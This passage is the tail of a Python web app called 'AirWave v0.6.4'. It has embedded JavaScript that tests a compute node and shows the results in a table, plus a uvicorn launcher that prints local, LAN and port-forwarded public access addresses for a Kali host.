  const statusDiv = document.getElementById('test-status');
  const stepsDiv = document.getElementById('test-steps');

  btn.disabled = true;
  btn.innerHTML = '<span class="spinner"></span> 测试中...';
  resultDiv.style.display = 'block';
  statusDiv.className = 'status-box status-running';
  statusDiv.innerHTML = '<span class="spinner"></span> 正在测试计算节点...';
  stepsDiv.innerHTML = '';

  try {
    const r = await fetch('/api/worker/test', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(cfg)
    });
    const data = await r.json();

    if (data.ok) {
      statusDiv.className = 'status-box status-success';
      statusDiv.innerHTML = '✓ 计算节点测试全部通过，可以正常使用';
    } else {
      statusDiv.className = 'status-box status-failed';
      statusDiv.innerHTML = '✗ 测试未通过，请检查下方失败项';
    }

    if (data.results && data.results.length) {
      let html = '<table><thead><tr><th>检测项</th><th>状态</th><th>详情</th></tr></thead><tbody>';
      data.results.forEach(step => {
        const badge = step.ok
          ? '<span class="badge badge-green">通过</span>'
          : '<span class="badge badge-red">失败</span>';
        html += `<tr>
          <td style="font-weight:500">${escapeHtml(step.name)}</td>
          <td>${badge}</td>
          <td style="color:var(--text2);font-size:12px">${escapeHtml(step.detail || '')}</td>
        </tr>`;
      });
      html += '</tbody></table>';
      stepsDiv.innerHTML = html;
    }
  } catch (e) {
    statusDiv.className = 'status-box status-failed';
    statusDiv.textContent = '请求失败: ' + e.message;
  }

  btn.disabled = false;
  btn.textContent = '测试连接';
}

// 初始化
loadConfig();
</script>
</body>
</html>
"""

if __name__ == "__main__":
    import uvicorn
    print("=" * 55)
    print("  AirWave v0.6.4 已启动")
    print("  Kali 本地:  http://127.0.0.1:8000")
    print("  局域网访问: http://<Kali-IP>:8000")
    print("  公网访问:   路由器映射 8000 端口 -> Kali")
    print("=" * 55)
    uvicorn.run(app, host="0.0.0.0", port=8000)



